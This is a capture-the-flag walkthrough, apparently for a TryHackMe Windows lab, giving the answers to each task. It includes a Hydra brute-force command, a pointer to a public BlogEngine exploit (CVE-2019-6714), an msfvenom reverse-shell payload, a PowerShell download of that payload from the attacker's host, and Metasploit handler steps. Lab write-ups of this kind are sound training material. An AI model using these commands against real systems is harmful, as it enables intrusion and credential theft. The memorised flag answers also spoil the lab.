# Deploy the vulnerable Windows machine
## Deploy the machine and access its web server 
**No answer needed**

## Whats the name of the clown displayed on the homepage
**Pennywise**

# Using Hydra to brute-force a login
## What request type is the Windows website login form using?
Use the Network-Tab of the Developer-Tools on your device, go to the login page and try to login to the site. In the network-tab you find the attempted login including the request type.

**POST**

## Guess a username, choose a password wordlist and gain credentials to a user account!
Use the Network-Tab of the Developert-Tools again. Send a request and copy the request in its raw-form. Exchange the username for "admin" and the password with "^PASS^". Now run `hydra -t 64 -l admin -P /Path/to/wordlists IP http-post-form "/Account/login.aspx?ReturnURL=/admin/:Request:Login failed"` and you get the password.

**1qaz2wsx**

## Below is a mini cheatsheet
**No answer needed**

# Compromise the machine
## Now you have logged into the website, are you able to identify the version of the BlogEngine?
Navigate to "IP/admin/about.cshtml" and you get the answer.

**3.3.6.0**

## What is the CVE?
Go to https://www.exploit-db.com/ and search for "BlogEngine". Select the exploit with the correct version and marked as verified.

**CVE-2019-6714**

## Using the public exploit, gain initial access to the server.<br/>Who is the webserver running as?
Download the found exploit and follow the given instructions. After the reverse-shell is established you can run `whoami` to get the desired information.

**iis apppool\blog**

# Windows Privilege Escalation
## If you don't know how to do this, I suggest completing the Metasploit room first!

THM gives us the tip to generate a reverse-shell, upload it and execute it manually. To do so run `msfvenom -p windows/meterpreter/reverse_tcp -a x86 LHOST=YOUR_IP LPORT=YOUR_PORT -f exe -o shell.exe` on your device. In the same directory run `python3 -m http.server PORT` to start a server. On the target device run `powershell -c wget "http://IP:PORT/shell.exe" -outfile "shell.exe". On your device start metasploit by running `mfsconsole`. Enter `use exploit/multi/handler` and `set payload windows/meterpreter/reverse_tcp` set the options to the specifics of your device and start the handler. On the target device start the shell by entering `shell.exe` and a meterpreter-reverse-shell should be established.

**No answer needed**

## What is the OS version of this windows machine?
Run 'sysinfo' 

**Windows 2012 R2 (6.3 Build 9600).**

## What is the name of the abnormal service running?
Get a winPEAS.exe and upload it to the target and run it using the initial shell. Among the running processes one process is marked by winPEAS: "WScheduler.exe" the "W" stands for "Windows"

**WindowsScheduler**




